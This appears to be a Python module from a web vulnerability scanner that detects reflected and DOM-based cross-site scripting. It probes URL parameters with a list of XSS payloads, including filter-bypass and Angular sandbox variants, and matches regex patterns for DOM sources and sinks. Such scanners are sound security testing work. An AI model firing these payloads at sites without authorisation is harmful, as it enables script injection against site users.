"""Cross-Site Scripting (XSS) detection module - Reflected, DOM-based, Stored indicators."""

import re
from typing import List
from modules.base import BaseModule
from core.config import Finding

XSS_PAYLOADS = [
    {"payload": "<vxray{rand}>", "name": "html_tag", "check": lambda r, rand: f"<vxray{rand}>" in r},
    {"payload": "\"><vxray{rand}>", "name": "attr_break_dq", "check": lambda r, rand: f"<vxray{rand}>" in r},
    {"payload": "'><vxray{rand}>", "name": "attr_break_sq", "check": lambda r, rand: f"<vxray{rand}>" in r},
    {"payload": "</script><vxray{rand}>", "name": "script_break", "check": lambda r, rand: f"<vxray{rand}>" in r},
    {"payload": "<svg onload=alert({rand})>", "name": "svg_onload", "check": lambda r, rand: f"<svg onload=alert({rand})>" in r.lower()},
    {"payload": "<img src=x onerror=alert({rand})>", "name": "img_onerror", "check": lambda r, rand: f"onerror=alert({rand})" in r.lower()},
    {"payload": "<body onload=alert({rand})>", "name": "body_onload", "check": lambda r, rand: f"onload=alert({rand})" in r.lower()},
    {"payload": "<details open ontoggle=alert({rand})>", "name": "details_ontoggle", "check": lambda r, rand: f"ontoggle=alert({rand})" in r.lower()},
    {"payload": "<iframe src=\"javascript:alert({rand})\">", "name": "iframe_js", "check": lambda r, rand: f"javascript:alert({rand})" in r.lower()},
    {"payload": "<marquee onstart=alert({rand})>", "name": "marquee_onstart", "check": lambda r, rand: f"onstart=alert({rand})" in r.lower()},
    {"payload": "\" onfocus=\"alert({rand})\" autofocus=\"", "name": "onfocus_dq", "check": lambda r, rand: f"onfocus=\"alert({rand})\"" in r.lower()},
    {"payload": "' onfocus='alert({rand})' autofocus='", "name": "onfocus_sq", "check": lambda r, rand: f"onfocus='alert({rand})'" in r.lower()},
    {"payload": "\" onmouseover=\"alert({rand})\"", "name": "onmouseover_dq", "check": lambda r, rand: f"onmouseover=\"alert({rand})\"" in r.lower()},
    {"payload": "javascript:alert({rand})", "name": "js_protocol", "check": lambda r, rand: f"javascript:alert({rand})" in r.lower()},
    {"payload": "'-alert({rand})-'", "name": "js_context_sq", "check": lambda r, rand: f"-alert({rand})-" in r},
    {"payload": "\"-alert({rand})-\"", "name": "js_context_dq", "check": lambda r, rand: f"-alert({rand})-" in r},
    {"payload": "</title><script>alert({rand})</script>", "name": "title_break", "check": lambda r, rand: f"<script>alert({rand})</script>" in r.lower()},
    {"payload": "</textarea><script>alert({rand})</script>", "name": "textarea_break", "check": lambda r, rand: f"<script>alert({rand})</script>" in r.lower()},
    # Encoding bypass payloads
    {"payload": "<scr<script>ipt>alert({rand})</scr</script>ipt>", "name": "nested_script", "check": lambda r, rand: f"alert({rand})" in r},
    {"payload": "<svg/onload=alert({rand})>", "name": "svg_nospace", "check": lambda r, rand: f"onload=alert({rand})" in r.lower()},
    {"payload": "<svg\tonload=alert({rand})>", "name": "svg_tab", "check": lambda r, rand: f"onload=alert({rand})" in r.lower()},
    {"payload": "<ScRiPt>alert({rand})</ScRiPt>", "name": "mixed_case_script", "check": lambda r, rand: f"alert({rand})" in r.lower()},
    {"payload": "<<script>alert({rand})//<</script>", "name": "double_open", "check": lambda r, rand: f"alert({rand})" in r},
    {"payload": "%3Csvg%20onload%3Dalert({rand})%3E", "name": "url_encoded_svg", "check": lambda r, rand: f"onload=alert({rand})" in r.lower()},
    # Template-based
    {"payload": "${{{rand}}}", "name": "template_literal", "check": lambda r, rand: f"${{{rand}}}" in r},
    # Angular-specific
    {"payload": "{{{{constructor.constructor('alert({rand})')()}}}}", "name": "angular_sandbox", "check": lambda r, rand: f"alert({rand})" in r},
]

DOM_SOURCES = [
    r'document\.location', r'document\.URL', r'document\.documentURI',
    r'document\.referrer', r'window\.location', r'location\.hash',
    r'location\.search', r'location\.href', r'document\.cookie',
    r'window\.name', r'document\.baseURI',
]

DOM_SINKS = [
    r'\.innerHTML\s*=', r'\.outerHTML\s*=', r'document\.write\s*\(',
    r'document\.writeln\s*\(', r'eval\s*\(', r'setTimeout\s*\(\s*["\']',
    r'setInterval\s*\(\s*["\']', r'new\s+Function\s*\(',
    r'\.insertAdjacentHTML\s*\(', r'\.srcdoc\s*=',
    r'\$\(\s*["\'].*["\'].*\)\.html\s*\(', r'\.setAttribute\s*\(\s*["\']on',
    r'\.src\s*=', r'\.href\s*=', r'jQuery\.html\s*\(',
    r'\.append\s*\(', r'\.prepend\s*\(', r'\.after\s*\(', r'\.before\s*\(',
]


class XSSModule(BaseModule):
    name = "xss"
    description = "Cross-Site Scripting Detection (Reflected, DOM-based)"

    async def scan(self, url: str) -> List[Finding]:
        findings = []
        params = self._extract_params(url)

        if not params:
            dom_findings = await self._check_dom_xss(url)
            findings.extend(dom_findings)
            return findings

        for param_name in params:
            reflected = await self._test_reflected(url, param_name)
            if reflected:
                findings.append(reflected)

        dom_findings = await self._check_dom_xss(url)
        findings.extend(dom_findings)
        return findings

    async def _test_reflected(self, url: str, param: str) -> Finding | None:
        rand = self._random_string(6)
        canary = f"vxr{rand}xyz"

        self._log_payload("reflection_test", url)
        test_url = self._replace_param(url, param, canary)
        resp = await self.http.get(test_url)

        if resp.error or canary not in resp.text:
            return None

        context = self._detect_context(resp.text, canary)
        self._log_payload(f"reflected_in_{context}", url)

        for xss_test in XSS_PAYLOADS:
            rand2 = self._random_int(10000, 99999)
            payload = xss_test["payload"].format(rand=rand2)

            self._log_payload(f"xss-{xss_test['name']}", url)
            test_url = self._replace_param(url, param, payload)
            resp = await self.http.get(test_url)

            if resp.error:
                continue

            if xss_test["check"](resp.text, rand2):
                self._log_hit(f"xss-{xss_test['name']}", url)
                return self._make_finding(
                    severity="high",
                    title=f"Reflected XSS ({xss_test['name']})",
                    url=url,
                    description=f"Reflected XSS in parameter '{param}'. "
                                f"Input reflected without encoding in {context} context. "
                                f"Attacker can execute arbitrary JavaScript in victim's browser.",
                    evidence=self._extract_xss_context(resp.text, str(rand2)),
                    param=param, payload=payload,
                    remediation="Context-specific output encoding. Use Content-Security-Policy. "
                                "Apply HTML entity, JS, URL encoding as appropriate.",
                    cwe="CWE-79", owasp="A05:2025 Injection", cvss=6.1,
                    references=["https://owasp.org/www-community/attacks/xss/"],
                )
        return None

    async def _check_dom_xss(self, url: str) -> List[Finding]:
        findings = []
        resp = await self.http.get(url, cache=True)
        if resp.error:
            return findings

        self._log_payload("dom-xss-analysis", url)
        for source_pattern in DOM_SOURCES:
            source_matches = re.findall(source_pattern, resp.text)
            if not source_matches:
                continue
            for sink_pattern in DOM_SINKS:
                sink_matches = re.findall(sink_pattern, resp.text)
                if sink_matches:
                    script_blocks = re.findall(r'<script[^>]*>(.*?)</script>', resp.text, re.DOTALL | re.IGNORECASE)
                    for block in script_blocks:
                        if re.search(source_pattern, block) and re.search(sink_pattern, block):
                            self._log_hit("dom-xss-source-to-sink", url)
                            findings.append(self._make_finding(
                                severity="medium",
                                title="Potential DOM-based XSS",
                                url=url,
                                description=f"DOM XSS pattern: source ({source_matches[0]}) flows into sink ({sink_matches[0]}).",
                                evidence=f"Source: {source_matches[0]}, Sink: {sink_matches[0]}",
                                remediation="Use textContent instead of innerHTML. Sanitize before DOM insertion.",
                                cwe="CWE-79", owasp="A05:2025 Injection", cvss=6.1,
                            ))
                            return findings
        return findings

    def _detect_context(self, html_text: str, canary: str) -> str:
        idx = html_text.find(canary)
        if idx == -1:
            return "unknown"
        before = html_text[max(0, idx - 100):idx]
        if re.search(r'<script[^>]*>[^<]*$', before, re.IGNORECASE):
            return "javascript"
        if re.search(r'=["\'][^"\']*$', before):
            return "attribute"
        if re.search(r'<\w+[^>]*$', before):
            return "tag"
        if re.search(r'<!--', before) and '-->' not in before[before.rfind('<!--'):]:
            return "comment"
        return "html_body"

    def _extract_xss_context(self, text: str, marker: str) -> str:
        idx = text.find(marker)
        if idx == -1:
            return ""
        start = max(0, idx - 50)
        end = min(len(text), idx + 50)
        return text[start:end].strip()
